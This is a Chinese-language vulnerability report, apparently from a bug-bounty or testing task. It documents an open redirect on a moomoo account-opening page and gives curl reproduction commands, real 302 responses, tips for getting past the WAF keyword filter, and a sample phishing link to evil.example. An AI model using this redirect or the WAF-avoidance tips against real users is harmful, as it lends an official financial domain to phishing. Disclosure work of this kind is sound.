# moomoo 开户站 android-file-preview 开放重定向（url 参数直写 Location）

## 结论
`GET https://openaccount.sg.moomoo.com/setup-page/android-file-preview?url=<任意URL>`
→ `302`，`Location: <任意URL>&encrypted=undefined`（入参原样拼接，无白名单/归属校验）。
匿名可触发；同主机其它 `/setup-page/*` 均 302 到 passport SSO 门，仅该具体路由在匿名白名单内。
服务端不做取图（dnslog 9 个唯一子域零记录）→ 纯客户端开放重定向，**不是** SSRF。

## 前置条件
- 无需登录、无需 Cookie、无需任何 header（UA 随意）。
- 出口必须是真实外部网络：`curl --noproxy '*'`，否则本机/环境代理可能改写跳转造成假象。
- 目的域名不要命中 EdgeOne WAF 关键词策略（`example.com` 会被 566 Waf Forbid；dnslog 域名、裸 IP、169.254.169.254 实测放行）。

## 复现步骤

### 1) 核心一发
```bash
curl -sS -D - -o /dev/null --noproxy '*' \
  'https://openaccount.sg.moomoo.com/setup-page/android-file-preview?url=http%3A%2F%2Fp39256a.syl8ae.dnslog.cn%2F'
```
实测响应：
```
HTTP/1.1 302 Found
Server: fgw_web_conn/1.2.0
Location: http://p39256a.syl8ae.dnslog.cn/&encrypted=undefined
Content-Length: 143
```

### 2) 让落地 URL 干净（用 # 吞掉后缀）
```bash
curl -sS -D - -o /dev/null --noproxy '*' \
  'https://openaccount.sg.moomoo.com/setup-page/android-file-preview?url=http%3A%2F%2Fp39256d.syl8ae.dnslog.cn%2F%23'
```
实测：
```
HTTP/1.1 302 Found
Location: http://p39256d.syl8ae.dnslog.cn/#&encrypted=undefined
```
浏览器解析时 `#&encrypted=undefined` 为片段，实际请求到攻击站的路径是 `/`。

### 3) 对照组（判定必要条件）
```bash
# a. 无 url 参数 —— 应为同路由默认回跳，证明这是"跳转壳"
curl -sS -D - -o /dev/null --noproxy '*' \
  'https://openaccount.sg.moomoo.com/setup-page/android-file-preview'
#   → 302 Location: /setup-page/index?

# b. 同主机不存在的 setup-page 路由 —— 应被 SSO 兜底门拦截
curl -sS -D - -o /dev/null --noproxy '*' \
  'https://openaccount.sg.moomoo.com/setup-page/zzqnotexist39256'
#   → 302 Location: https://passport.moomoo.com/?target=https%3A%2F%2Fopenaccount.sg.moomoo.com%2Fsetup-page%2Fzzqnotexist39256...&type=login

# c. 其它区域主机同路径（预期不可触发）
#   openaccount.my / openaccount.au / openaccount.ca / openaccount2.us
#   → 匿名一律 302 到 passport SSO 门
```

### 4) 排除 SSRF（若怀疑服务端会去取 url）
用 dnslog 生成多个**唯一**子域，逐个打一发，再回查记录：
```
GET http://www.dnslog.cn/getrecords.php   （携带 getdomain.php 下发的 PHPSESSID）
→ []
```
实测 9 个唯一子域（p39256a/b/c/d/s 及 my/au/ca/us 前缀）连续 3 次回查均空 → 服务端未发起任何解析/请求，纯浏览器端跳转。

## 判据
成立需同时满足：
1. 302 且 `Location` 的 scheme+host 段完全等于入参中的外部域名；
2. `Server: fgw_web_conn/1.2.0`（moomoo 统一接入层指纹）；
3. 无 Cookie / 匿名态即生效；
4. 对照 b 中被 SSO 门拦截 → 说明不是"整站放行"，而是该路由自身漏了校验（可信度更高）。

## 影响
攻击者可发送形如
`https://openaccount.sg.moomoo.com/setup-page/android-file-preview?url=http://evil.example/#`
的"官方金融开户域"链接，受害者 302 落地到外部站点 → 钓鱼页/仿冒登录页可信度大幅提升。
仅浏览器跳转、无内容落地，定级 low。

## 失败常见原因
| 现象 | 原因 |
|---|---|
| 566 Waf Forbid | url 里的域名命中 EdgeOne 关键词策略（如 example.com），换未命中关键词的域名 |
| Location 被改写 / 连接诡异 | 走了本机或环境代理，改 `--noproxy '*'` |
| 302 到 passport | 打的是 .my/.au/.ca/us 等其它区域主机，或用了不存在的 setup-page 路由 |
| 期望有服务端请求 | 本漏洞就是纯客户端跳转，dnslog 不会有记录 |

## 产物
原始响应落盘：`app/data/tasks/20/i39256/`（anon_dns1.hdr、base_noparam.hdr、t_sg.py、t_sg2.py、t_hosts.py）。